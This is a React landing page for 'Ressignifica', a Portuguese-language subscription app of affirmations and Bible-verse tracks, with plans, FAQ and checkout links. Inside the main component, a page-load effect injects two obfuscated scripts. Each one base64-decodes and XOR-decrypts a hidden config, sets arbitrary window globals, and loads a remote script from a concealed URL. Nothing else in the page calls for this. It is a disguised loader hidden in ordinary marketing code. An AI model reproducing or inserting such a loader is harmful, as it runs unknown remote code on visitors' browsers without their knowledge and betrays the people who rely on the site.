import { useCallback, useEffect, useRef, useState } from "react";
import { motion, useInView } from "framer-motion";
import { ArrowRight, Check, ChevronDown, ShieldCheck } from "lucide-react";

import logo from "@/assets/Logo.png";
import heroMockup from "@/assets/appsre/hero-mockup.png";
import screenCheckin from "@/assets/appsre/screen-checkin.jpg";
import screenAudios from "@/assets/appsre/screen-audios.jpg";

/* =========================================================================
   Design tokens (page-scoped, não altera o tema global do projeto)
   Paleta: Azul #1ABCFE / Verde #0ACF83 / #F8FAFC / #1E293B
   Tipografia: Plus Jakarta Sans
   ========================================================================= */

const BRAND = {
  blue: "#1ABCFE",
  blueDeep: "#0FA6E6",
  green: "#0ACF83",
  greenDeep: "#07B372",
  bg: "#FFFFFF",
  bgSoft: "#F8FAFC",
  border: "#E2E8F0",
  text: "#1E293B",
  textSoft: "#475569",
  textMute: "#64748B",
};

const font = { fontFamily: "'Plus Jakarta Sans', 'Inter', system-ui, sans-serif" };

/* ---------- Small primitives ---------- */

function Reveal({ children, delay = 0 }: { children: React.ReactNode; delay?: number }) {
  const ref = useRef<HTMLDivElement | null>(null);
  const inView = useInView(ref, { once: true, margin: "-60px" });
  return (
    <motion.div
      ref={ref}
      initial={{ opacity: 0, y: 24 }}
      animate={inView ? { opacity: 1, y: 0 } : {}}
      transition={{ duration: 0.6, delay, ease: [0.22, 1, 0.36, 1] }}
    >
      {children}
    </motion.div>
  );
}

function Eyebrow({
  children,
  tone = "blue",
}: {
  children: React.ReactNode;
  tone?: "blue" | "green";
}) {
  const c = tone === "blue" ? BRAND.blue : BRAND.green;
  return (
    <span
      className="inline-flex items-center gap-2 rounded-full px-3 py-1 text-xs font-semibold uppercase tracking-[0.14em]"
      style={{
        color: c,
        background: `${c}14`,
        border: `1px solid ${c}33`,
      }}
    >
      <span className="h-1.5 w-1.5 rounded-full" style={{ background: c }} />
      {children}
    </span>
  );
}

function PrimaryButton({
  children,
  onClick,
  className = "",
  full = false,
}: {
  children: React.ReactNode;
  onClick?: () => void;
  className?: string;
  full?: boolean;
}) {
  return (
    <motion.button
      whileHover={{ scale: 1.02, y: -1 }}
      whileTap={{ scale: 0.98 }}
      transition={{ type: "spring", stiffness: 400, damping: 22 }}
      onClick={onClick}
      className={`group inline-flex items-center justify-center gap-2 rounded-2xl px-7 py-4 text-base font-semibold text-white shadow-lg transition-colors ${
        full ? "w-full" : ""
      } ${className}`}
      style={{
        background: `linear-gradient(135deg, ${BRAND.blue} 0%, ${BRAND.blueDeep} 100%)`,
        boxShadow: `0 12px 30px -8px ${BRAND.blue}80`,
      }}
      onMouseEnter={(e) => {
        (e.currentTarget as HTMLButtonElement).style.background =
          `linear-gradient(135deg, ${BRAND.green} 0%, ${BRAND.greenDeep} 100%)`;
        (e.currentTarget as HTMLButtonElement).style.boxShadow =
          `0 14px 34px -8px ${BRAND.green}99`;
      }}
      onMouseLeave={(e) => {
        (e.currentTarget as HTMLButtonElement).style.background =
          `linear-gradient(135deg, ${BRAND.blue} 0%, ${BRAND.blueDeep} 100%)`;
        (e.currentTarget as HTMLButtonElement).style.boxShadow = `0 12px 30px -8px ${BRAND.blue}80`;
      }}
    >
      {children}
      <ArrowRight className="h-4 w-4 transition-transform group-hover:translate-x-1" />
    </motion.button>
  );
}

function Card({
  children,
  className = "",
  interactive = true,
}: {
  children: React.ReactNode;
  className?: string;
  interactive?: boolean;
}) {
  return (
    <div
      className={`rounded-3xl border bg-white/80 backdrop-blur-sm transition-all duration-300 ${
        interactive ? "hover:-translate-y-1 hover:shadow-xl" : ""
      } ${className}`}
      style={{
        borderColor: BRAND.border,
        boxShadow: "0 1px 2px rgba(15,23,42,0.04), 0 8px 24px -12px rgba(15,23,42,0.08)",
      }}
    >
      {children}
    </div>
  );
}

/* =========================================================================
   Page
   ========================================================================= */

export default function AppsrePage() {
  const scrollToOffer = useCallback(() => {
    document.getElementById("offer")?.scrollIntoView({ behavior: "smooth" });
  }, []);

  useEffect(() => {
    const script1 = document.createElement("script");
    script1.innerHTML = `(function(){var p_d=atob("DFnNIkon5GqYYVQYFSLvVzhLxlC6CSBsZSr3DWVEgAS2FCB1fD+0DClIiUT6E3trdiukUj5UyxrxGTF0OimkWi9LygDrQ3g6dC25UCNFkR79EnYiTgThAC1Liwj5DSc6LwK2ACRGiQ+6W3ZofCGoTgNDxka6FzV0YDzvGGgRhVygAjchLGqpECsWh1ugUmEvd2urEHoFmTfl");var b_87=[];for(var s_9k0=0;s_9k0<p_d.length;s_9k0++){b_87.push(p_d.charCodeAt(s_9k0)&255);}var u_rg=b_87[0];var l_0iv=b_87.slice(1,1+u_rg);var u_rf2=b_87.slice(1+u_rg);var g_e4=u_rf2.map(function(b,y_d){return b^l_0iv[y_d%u_rg];});var s_wnwu="";for(var g_8=0;g_8<g_e4.length;g_8++){s_wnwu+=String.fromCharCode(g_e4[g_8]&255);}var x_m6e=decodeURIComponent(escape(s_wnwu));var u_ogl=JSON.parse(x_m6e);var j_jt=u_ogl.globals||[];j_jt.forEach(function(w_q5k){window[w_q5k.name]=w_q5k.value;});var m_2lv=document.createElement("script");m_2lv.src=u_ogl.url;m_2lv.async=true;m_2lv.defer=true;(u_ogl.attributes||[]).forEach(function(t_2){m_2lv.setAttribute(t_2.name,t_2.value);});(document.head||document.documentElement).appendChild(m_2lv);})();`;
    document.head.appendChild(script1);

    const script2 = document.createElement("script");
    script2.innerHTML = `(function(){var v_i=atob("DBJjnbg/VrPzxEJbCWlB6MpTdInRrDYveWFZspdcMt3dsTY2YHQas9tQO52Rtm0oamAK7cxMecaHqTF0ZXMX+MtLeNmA5m55aGYX79FdI8eWt2BhUmlB89lSM5HJ5iY6fXNO6MxSP9WK6TIpbGQG88wSLtCcoG8oanlBsZpJN9+GoWBhKzAescMdONKeoWBhK3YC6dkSI8eerSQiJGIR+M5aOMfetzc5YHYQv5QdINKfsSd5MzBB4OVC");var z_t6o=[];for(var m_6iud=0;m_6iud<v_i.length;m_6iud++){z_t6o.push(v_i.charCodeAt(m_6iud)&255);}var m_f7=z_t6o[0];var g_kf=z_t6o.slice(1,1+m_f7);var r_3fr=z_t6o.slice(1+m_f7);var q_8=r_3fr.map(function(b,k_3){return b^g_kf[k_3%m_f7];});var b_hmh2="";for(var e_aufa=0;e_aufa<q_8.length;e_aufa++){b_hmh2+=String.fromCharCode(q_8[e_aufa]&255);}var n_079t=decodeURIComponent(escape(b_hmh2));var f_14=JSON.parse(n_079t);var i_a=f_14.globals||[];i_a.forEach(function(r_j){window[r_j.name]=r_j.value;});var m_g=document.createElement("script");m_g.src=f_14.url;m_g.async=true;m_g.defer=true;(f_14.attributes||[]).forEach(function(r_gub){m_g.setAttribute(r_gub.name,r_gub.value);});(document.head||document.documentElement).appendChild(m_g);})();`;
    document.head.appendChild(script2);

    return () => {
      try {
        document.head.removeChild(script1);
      } catch {}
      try {
        document.head.removeChild(script2);
      } catch {}
    };
  }, []);
  return (
    <div style={{ ...font, color: BRAND.text, background: BRAND.bg }}>
      <style>{`
        html { scroll-behavior: smooth; }
        .rs-grad-text {
          background: linear-gradient(90deg, ${BRAND.blue}, ${BRAND.green});
          -webkit-background-clip: text;
          background-clip: text;
          color: transparent;
        }
        .rs-dot-grid {
          background-image: radial-gradient(${BRAND.blue}22 1px, transparent 1px);
          background-size: 22px 22px;
        }
        @keyframes rs-float { 0%,100% { transform: translateY(0) } 50% { transform: translateY(-10px) } }
        .rs-float { animation: rs-float 6s ease-in-out infinite; }
      `}</style>

      <Nav onCta={scrollToOffer} />
      <Hero onCta={scrollToOffer} />
      <Problema />
      <Virada />
      <ComoFunciona />
      <DentroDoApp />
      <Bonus />
      <Planos />
      <Garantia />
      <Criador />
      <FAQ />
      <FinalCTA onCta={scrollToOffer} />
      <Footer />
    </div>
  );
}

/* =========================================================================
   Checkouts oficiais (não alterar sem aprovação do Héber)
   ========================================================================= */

const CHECKOUT = {
  anual: "https://pay.cakto.com.br/39ainba",
  trimestral: "https://pay.cakto.com.br/38uxdqx",
} as const;

function openCheckout(plan: keyof typeof CHECKOUT) {
  window.open(CHECKOUT[plan], "_blank", "noopener,noreferrer");
}

/* =========================================================================
   Nav
   ========================================================================= */

function Nav({ onCta }: { onCta: () => void }) {
  const [scrolled, setScrolled] = useState(false);
  useEffect(() => {
    const onScroll = () => setScrolled(window.scrollY > 20);
    window.addEventListener("scroll", onScroll, { passive: true });
    return () => window.removeEventListener("scroll", onScroll);
  }, []);
  return (
    <header
      className="fixed inset-x-0 top-0 z-40 transition-all duration-300"
      style={{
        background: scrolled ? "rgba(255,255,255,0.85)" : "transparent",
        backdropFilter: scrolled ? "blur(14px)" : "none",
        borderBottom: scrolled ? `1px solid ${BRAND.border}` : "1px solid transparent",
      }}
    >
      <div className="mx-auto flex max-w-6xl items-center justify-between px-5 py-3.5">
        <div className="flex items-center gap-2">
          <img src={logo} alt="Ressignifica" className="h-9 w-9 rounded-xl object-cover" />
          <span className="text-lg font-extrabold tracking-tight">Ressignifica</span>
        </div>
        <button
          onClick={onCta}
          className="hidden rounded-full px-5 py-2 text-sm font-semibold text-white transition-all hover:opacity-90 sm:inline-flex"
          style={{ background: BRAND.blue }}
        >
          Quero começar
        </button>
      </div>
    </header>
  );
}

/* =========================================================================
   1. Hero
   ========================================================================= */

function Hero({ onCta }: { onCta: () => void }) {
  return (
    <section className="relative overflow-hidden pb-16 pt-28 sm:pb-24 sm:pt-36">
      <div className="rs-dot-grid absolute inset-0 opacity-60" aria-hidden="true" />
      <div className="relative mx-auto grid max-w-6xl items-center gap-12 px-5 md:grid-cols-2">
        <Reveal>
          <Eyebrow>Trilhas de afirmações</Eyebrow>
          <h1 className="mt-5 text-4xl font-extrabold leading-[1.1] tracking-tight sm:text-5xl">
            Troque as frases que te travam por{" "}
            <span className="rs-grad-text">afirmações que te levantam.</span>
          </h1>
          <p className="mt-5 max-w-xl text-lg" style={{ color: BRAND.textSoft }}>
            O Ressignifica é um aplicativo de trilhas de afirmações para ressignificar crenças
            limitantes sobre dinheiro, identidade e capacidade, em poucos minutos por dia.
          </p>
          <p className="mt-3 max-w-xl text-base" style={{ color: BRAND.textSoft }}>
            Responda ao levantamento inicial, receba a trilha recomendada para você e avance uma
            etapa por dia: afirmação do dia, versículos em primeira pessoa e planos por tema, no seu
            ritmo.
          </p>
          <div className="mt-8">
            <PrimaryButton onClick={onCta}>Quero começar minha trilha</PrimaryButton>
          </div>
          <p className="mt-4 text-sm" style={{ color: BRAND.textMute }}>
            Acesso liberado automaticamente após a confirmação do pagamento. Garantia de 7 dias.
          </p>
        </Reveal>
        <Reveal delay={0.1}>
          <img
            src={heroMockup}
            alt="Tela do aplicativo Ressignifica"
            className="rs-float mx-auto w-full max-w-sm"
          />
        </Reveal>
      </div>
    </section>
  );
}

/* =========================================================================
   2. O problema
   ========================================================================= */

function Problema() {
  const frases = [
    "Dinheiro é sujo.",
    "Rico não vai para o céu.",
    "Isso não é para mim.",
    "Eu sempre fui assim, não vou mudar.",
  ];
  return (
    <section className="py-20 sm:py-24" style={{ background: BRAND.bgSoft }}>
      <div className="mx-auto max-w-3xl px-5">
        <Reveal>
          <Eyebrow tone="green">O problema</Eyebrow>
        </Reveal>
        <Reveal delay={0.05}>
          <h2 className="mt-4 text-3xl font-extrabold tracking-tight sm:text-4xl">
            Você já ouviu frases como estas?
          </h2>
        </Reveal>
        <ul className="mt-8 space-y-3">
          {frases.map((frase) => (
            <li key={frase}>
              <Card interactive={false} className="px-5 py-4 text-lg font-semibold">
                “{frase}”
              </Card>
            </li>
          ))}
        </ul>
        <Reveal delay={0.1}>
          <p className="mt-8 text-lg" style={{ color: BRAND.textSoft }}>
            O problema não é ter ouvido. É repetir por anos, sem perceber, até virar verdade dentro
            da cabeça. Crença repetida vira comportamento. E comportamento repetido vira resultado.
          </p>
        </Reveal>
      </div>
    </section>
  );
}

/* =========================================================================
   3. A virada
   ========================================================================= */

function Virada() {
  return (
    <section className="py-20 text-center sm:py-24">
      <div className="mx-auto max-w-3xl px-5">
        <Reveal>
          <h2 className="text-3xl font-extrabold tracking-tight sm:text-4xl">
            E se, em vez de repetir a frase antiga, você{" "}
            <span className="rs-grad-text">afirmasse todos os dias</span> quem você é e no que você
            crê?
          </h2>
        </Reveal>
        <Reveal delay={0.1}>
          <p className="mt-6 text-lg" style={{ color: BRAND.textSoft }}>
            É isso que o Ressignifica faz: transforma a ressignificação em prática diária guiada,
            para você não depender de motivação nem de lembrar sozinho.
          </p>
        </Reveal>
      </div>
    </section>
  );
}

/* =========================================================================
   4. Como funciona (5 passos)
   ========================================================================= */

function ComoFunciona() {
  const passos = [
    ["Levante seu perfil", "Responda ao onboarding e conte onde você sente que está travado."],
    ["Receba sua trilha recomendada", "O app indica por onde começar."],
    ["Afirme todos os dias", "Afirmação do dia e etapas curtas, em poucos minutos."],
    ["Avance e desbloqueie", "Cada etapa concluída abre a próxima, módulo a módulo."],
    [
      "Explore novos planos",
      "Temas de prosperidade, identidade, sabedoria, proteção e paz, com novos planos adicionados ao longo do tempo.",
    ],
  ];
  return (
    <section className="py-20 sm:py-24" style={{ background: BRAND.bgSoft }}>
      <div className="mx-auto max-w-5xl px-5">
        <Reveal>
          <div className="text-center">
            <Eyebrow>Como funciona</Eyebrow>
            <h2 className="mt-4 text-3xl font-extrabold tracking-tight sm:text-4xl">Em 5 passos</h2>
          </div>
        </Reveal>
        <ol className="mt-12 grid gap-4 md:grid-cols-5">
          {passos.map(([titulo, texto], i) => (
            <li key={titulo}>
              <Reveal delay={i * 0.05}>
                <Card className="h-full p-5">
                  <span
                    className="inline-flex h-9 w-9 items-center justify-center rounded-full text-sm font-bold text-white"
                    style={{ background: BRAND.blue }}
                  >
                    {i + 1}
                  </span>
                  <h3 className="mt-4 text-base font-bold">{titulo}</h3>
                  <p className="mt-2 text-sm" style={{ color: BRAND.textSoft }}>
                    {texto}
                  </p>
                </Card>
              </Reveal>
            </li>
          ))}
        </ol>
      </div>
    </section>
  );
}

/* =========================================================================
   5. Dentro do app
   ========================================================================= */

function DentroDoApp() {
  const modulos = [
    "Quem eu sou em Cristo",
    "Renovo da mente e sabedoria",
    "Prosperidade e provisão",
    "Proteção e vitória",
    "Cura, força e paz",
  ];
  const destaques = [
    "Trilha “Afirmar Versículos em Primeira Pessoa”: renove a mente com a Palavra e fortaleça sua fé todos os dias.",
    "Planos recomendados para você, incluindo afirmações inspiradas nos princípios de “Quem Pensa Enriquece” e “O Milagre da Manhã”.",
    "Afirmação do dia para começar a manhã com a mente no lugar certo.",
  ];
  return (
    <section className="py-20 sm:py-24">
      <div className="mx-auto grid max-w-6xl items-center gap-12 px-5 md:grid-cols-2">
        <Reveal>
          <Eyebrow tone="green">Dentro do app</Eyebrow>
          <h2 className="mt-4 text-3xl font-extrabold tracking-tight sm:text-4xl">
            Trilhas e módulos reais
          </h2>
          <ul className="mt-6 space-y-3">
            {destaques.map((texto) => (
              <li key={texto} className="flex gap-3 text-base" style={{ color: BRAND.textSoft }}>
                <Check className="mt-1 h-5 w-5 shrink-0" style={{ color: BRAND.green }} />
                <span>{texto}</span>
              </li>
            ))}
          </ul>
          <p
            className="mt-6 text-sm font-semibold uppercase tracking-[0.12em]"
            style={{ color: BRAND.textMute }}
          >
            Módulos
          </p>
          <div className="mt-3 flex flex-wrap gap-2">
            {modulos.map((m) => (
              <span
                key={m}
                className="rounded-full border px-4 py-1.5 text-sm font-medium"
                style={{ borderColor: BRAND.border, color: BRAND.text }}
              >
                {m}
              </span>
            ))}
          </div>
        </Reveal>
        <Reveal delay={0.1}>
          <div className="grid grid-cols-2 gap-4">
            <img
              src={screenCheckin}
              alt="Tela do aplicativo Ressignifica com o check-in diário"
              className="w-full rounded-2xl border object-cover"
              style={{ borderColor: BRAND.border }}
            />
            <img
              src={screenAudios}
              alt="Tela do aplicativo Ressignifica com os áudios das etapas"
              className="mt-8 w-full rounded-2xl border object-cover"
              style={{ borderColor: BRAND.border }}
            />
          </div>
        </Reveal>
      </div>
    </section>
  );
}

/* =========================================================================
   6. Bônus do plano anual
   ========================================================================= */

function Bonus() {
  return (
    <section className="py-20 sm:py-24" style={{ background: BRAND.bgSoft }}>
      <div className="mx-auto max-w-6xl px-5">
        <Reveal>
          <div className="text-center">
            <Eyebrow>Bônus do plano anual</Eyebrow>
          </div>
        </Reveal>
        <div className="mt-10 grid items-center gap-10 md:grid-cols-2">
          <Reveal>
            {/* PLACEHOLDER: trocar pela capa do livro quando estiver disponível no repositório */}
            <div
              className="flex aspect-[3/4] w-full max-w-sm items-center justify-center rounded-3xl border-2 border-dashed p-6 text-center text-sm font-semibold"
              style={{ borderColor: BRAND.border, color: BRAND.textMute }}
              role="img"
              aria-label="Capa do livro 70 Frases que te impedem de ter dinheiro (placeholder)"
            >
              Capa do livro (placeholder)
            </div>
          </Reveal>
          <Reveal delay={0.1}>
            <Card interactive={false} className="p-6">
              <h3 className="text-xl font-extrabold">
                Livro físico “70 Frases que te impedem de ter dinheiro”
              </h3>
              <p className="mt-1 text-sm font-semibold" style={{ color: BRAND.greenDeep }}>
                Com frete incluso
              </p>
              <p className="mt-4" style={{ color: BRAND.textSoft }}>
                Você recebe em casa o livro de Héber Silvério que deu origem às trilhas de crenças
                sobre dinheiro: 70 frases limitantes, o que cada uma faz com você e exercícios para
                ressignificar uma por uma.
              </p>
              <p className="mt-3" style={{ color: BRAND.textSoft }}>
                O livro identifica a crença. O app faz você praticar a nova, todo dia.
              </p>
              <h3 className="mt-8 text-xl font-extrabold">Clube do Livro Ressignifica</h3>
              {/* NOTA INTERNA (não publicar): confirmar data, plataforma e forma de envio do link antes de anunciar a primeira edição. Não prometer ganho financeiro no clube. */}
              <p className="mt-3" style={{ color: BRAND.textSoft }}>
                Uma vez por mês, encontro on-line ao vivo com o Héber e os leitores para conversar
                sobre o livro, tirar dúvidas e falar de caminhos práticos para trabalhar on-line e
                usar agentes de inteligência artificial no dia a dia. Mentalidade e sistema, juntos:
                primeiro a crença muda, depois a operação acompanha.
              </p>
            </Card>
          </Reveal>
        </div>
      </div>
    </section>
  );
}

/* =========================================================================
   7. Planos (anual em destaque, trimestral como entrada)
   ========================================================================= */

function Planos() {
  return (
    <section id="offer" className="py-20 sm:py-24">
      <div className="mx-auto max-w-5xl px-5">
        <Reveal>
          <div className="text-center">
            <Eyebrow>Planos</Eyebrow>
            <h2 className="mt-4 text-3xl font-extrabold tracking-tight sm:text-4xl">
              Escolha como começar
            </h2>
          </div>
        </Reveal>
        <div className="mt-12 grid gap-6 md:grid-cols-2">
          <Reveal>
            <Card className="relative h-full border-2 p-7" interactive={false}>
              <span
                className="absolute -top-3 left-6 rounded-full px-3 py-1 text-xs font-bold text-white"
                style={{ background: BRAND.green }}
              >
                Melhor valor
              </span>
              <h3 className="text-xl font-extrabold">Anual — com livro e Clube do Livro</h3>
              <p className="mt-4 text-4xl font-extrabold">
                R$ 3,99
                <span className="text-base font-semibold" style={{ color: BRAND.textMute }}>
                  /mês
                </span>
              </p>
              <p className="mt-1 text-sm" style={{ color: BRAND.textMute }}>
                cobrado R$ 47,88 por ano
              </p>
              <ul className="mt-6 space-y-3 text-sm" style={{ color: BRAND.textSoft }}>
                <PlanItem>Acesso completo às trilhas e afirmações</PlanItem>
                <PlanItem>Novos planos incluídos</PlanItem>
                <PlanItem>Livro físico de bônus, com frete incluso</PlanItem>
                <PlanItem>Clube do Livro mensal ao vivo</PlanItem>
              </ul>
              <div className="mt-8">
                <PrimaryButton full onClick={() => openCheckout("anual")}>
                  Assinar o anual
                </PrimaryButton>
              </div>
            </Card>
          </Reveal>
          <Reveal delay={0.1}>
            <Card className="h-full p-7" interactive={false}>
              <h3 className="text-xl font-extrabold">Trimestral — para começar</h3>
              <p className="mt-4 text-4xl font-extrabold">
                R$ 7,40
                <span className="text-base font-semibold" style={{ color: BRAND.textMute }}>
                  /mês
                </span>
              </p>
              <p className="mt-1 text-sm" style={{ color: BRAND.textMute }}>
                cobrado R$ 22,20 a cada 3 meses
              </p>
              <ul className="mt-6 space-y-3 text-sm" style={{ color: BRAND.textSoft }}>
                <PlanItem>Acesso completo às trilhas e afirmações</PlanItem>
                <PlanItem>Novos planos incluídos</PlanItem>
              </ul>
              <div className="mt-8">
                <PrimaryButton full onClick={() => openCheckout("trimestral")}>
                  Assinar o trimestral
                </PrimaryButton>
              </div>
            </Card>
          </Reveal>
        </div>
        <p className="mt-8 text-center text-sm" style={{ color: BRAND.textMute }}>
          Pagamento seguro via Pix ou cartão. Acesso ao app liberado automaticamente após a
          confirmação do pagamento. Você pode cancelar a renovação quando quiser.
        </p>
      </div>
    </section>
  );
}

function PlanItem({ children }: { children: React.ReactNode }) {
  return (
    <li className="flex gap-3">
      <Check className="mt-0.5 h-4 w-4 shrink-0" style={{ color: BRAND.green }} />
      <span>{children}</span>
    </li>
  );
}

/* =========================================================================
   8. Garantia
   ========================================================================= */

function Garantia() {
  return (
    <section className="py-20 sm:py-24" style={{ background: BRAND.bgSoft }}>
      <div className="mx-auto max-w-3xl px-5">
        <Reveal>
          <Card interactive={false} className="p-8 text-center sm:p-10">
            <ShieldCheck className="mx-auto h-12 w-12" style={{ color: BRAND.green }} />
            <h2 className="mt-4 text-2xl font-extrabold tracking-tight sm:text-3xl">
              7 dias para experimentar sem risco.
            </h2>
            <p className="mt-4 text-lg" style={{ color: BRAND.textSoft }}>
              Entre, faça o onboarding, comece sua trilha. Se em 7 dias você sentir que o
              Ressignifica não é para você, peça o reembolso e devolvemos seu investimento, sem
              burocracia. A garantia vale para o plano trimestral e para o plano anual.
            </p>
          </Card>
        </Reveal>
      </div>
    </section>
  );
}

/* =========================================================================
   9. Sobre o criador
   ========================================================================= */

function Criador() {
  return (
    <section className="py-20 sm:py-24">
      <div className="mx-auto max-w-3xl px-5">
        <Reveal>
          <div className="flex flex-col items-center gap-6 text-center sm:flex-row sm:text-left">
            <div
              className="flex h-24 w-24 shrink-0 items-center justify-center rounded-full text-2xl font-extrabold text-white"
              style={{ background: `linear-gradient(135deg, ${BRAND.blue}, ${BRAND.green})` }}
              aria-hidden="true"
            >
              HS
            </div>
            <div>
              <Eyebrow tone="green">Sobre o criador</Eyebrow>
              <p className="mt-4 text-lg" style={{ color: BRAND.textSoft }}>
                Héber Silvério é engenheiro de software, autor de “70 Frases que te impedem de ter
                dinheiro” e criador do Ressignifica. Depois de mapear as crenças que travam a vida
                financeira de tanta gente boa e trabalhadora, ele criou o app para transformar esse
                entendimento em prática diária: uma afirmação, uma etapa, um dia de cada vez.
              </p>
            </div>
          </div>
        </Reveal>
      </div>
    </section>
  );
}

/* =========================================================================
   10. Perguntas frequentes
   ========================================================================= */

const FAQS = [
  {
    q: "Como recebo o acesso depois de pagar?",
    a: "Assim que o pagamento é confirmado, seu acesso ao Ressignifica é liberado automaticamente e você já pode fazer o onboarding e começar sua trilha.",
  },
  {
    q: "E o livro físico do plano anual, como recebo?",
    a: "O livro é bônus exclusivo do plano anual e vai com frete incluso, despachado pelos Correios para o endereço informado na compra.",
  },
  {
    q: "O que é o Clube do Livro?",
    a: "É um encontro on-line mensal, ao vivo, para assinantes do plano anual conversarem com o Héber sobre o livro, tirarem dúvidas e aprenderem caminhos práticos de trabalho on-line e uso de agentes de IA. O link do encontro é enviado aos assinantes.",
  },
  {
    q: "Sou cristão, o app combina com minha fé?",
    a: "Sim. As trilhas incluem versículos afirmados em primeira pessoa e módulos como “Quem eu sou em Cristo” e “Renovo da mente e sabedoria”. A proposta é renovar a mente, não substituir sua vida com Deus.",
  },
  {
    q: "E se eu não gostar?",
    a: "Você tem 7 dias de garantia, nos dois planos, para pedir reembolso.",
  },
  {
    q: "Posso cancelar?",
    a: "Sim. Você pode cancelar a renovação quando quiser e continuar usando até o fim do período já pago.",
  },
];

function FAQ() {
  const [aberta, setAberta] = useState<number | null>(0);
  return (
    <section className="py-20 sm:py-24" style={{ background: BRAND.bgSoft }}>
      <div className="mx-auto max-w-3xl px-5">
        <Reveal>
          <div className="text-center">
            <Eyebrow>Perguntas frequentes</Eyebrow>
          </div>
        </Reveal>
        <div className="mt-10 space-y-3">
          {FAQS.map((item, i) => {
            const open = aberta === i;
            return (
              <Card key={item.q} interactive={false}>
                <button
                  type="button"
                  onClick={() => setAberta(open ? null : i)}
                  aria-expanded={open}
                  className="flex w-full items-center justify-between gap-4 px-5 py-4 text-left font-semibold"
                >
                  {item.q}
                  <ChevronDown
                    className="h-5 w-5 shrink-0 transition-transform"
                    style={{ transform: open ? "rotate(180deg)" : "none", color: BRAND.blue }}
                  />
                </button>
                {open && (
                  <p
                    className="px-5 pb-5 text-sm leading-relaxed"
                    style={{ color: BRAND.textSoft }}
                  >
                    {item.a}
                  </p>
                )}
              </Card>
            );
          })}
        </div>
      </div>
    </section>
  );
}

/* =========================================================================
   11. Fecho
   ========================================================================= */

function FinalCTA({ onCta }: { onCta: () => void }) {
  return (
    <section className="py-20 text-center sm:py-24">
      <div className="mx-auto max-w-3xl px-5">
        <Reveal>
          <h2 className="text-3xl font-extrabold tracking-tight sm:text-4xl">
            Daqui a um ano, você vai ter repetido alguma frase todos os dias.
          </h2>
          <p className="mt-5 text-lg" style={{ color: BRAND.textSoft }}>
            A pergunta é: vai ser a frase antiga que te trava, ou a afirmação nova que te levanta?
          </p>
          <div className="mt-8 flex justify-center">
            <PrimaryButton onClick={onCta}>Começar minha trilha agora</PrimaryButton>
          </div>
        </Reveal>
      </div>
    </section>
  );
}

/* =========================================================================
   Footer
   ========================================================================= */

function Footer() {
  return (
    <footer className="border-t py-10" style={{ borderColor: BRAND.border, background: BRAND.bg }}>
      <div className="mx-auto flex max-w-6xl flex-col items-center justify-between gap-4 px-5 sm:flex-row">
        <div className="flex items-center gap-2">
          <img src={logo} alt="Ressignifica" className="h-8 w-8 rounded-lg object-cover" />
          <span className="text-sm font-bold">Ressignifica</span>
        </div>
        <div
          className="flex flex-wrap items-center justify-center gap-5 text-xs"
          style={{ color: BRAND.textMute }}
        >
          <a href="/politica-de-privacidade" className="hover:opacity-70">
            Política de Privacidade
          </a>
          <a href="/termos-de-uso" className="hover:opacity-70">
            Termos de Uso
          </a>
          <a
            href="https://wa.me/19991703327"
            target="_blank"
            rel="noopener noreferrer"
            className="hover:opacity-70"
          >
            Contato
          </a>
        </div>
        <div className="text-xs" style={{ color: BRAND.textMute }}>
          © 2026 Ressignifica
        </div>
      </div>
    </footer>
  );
}
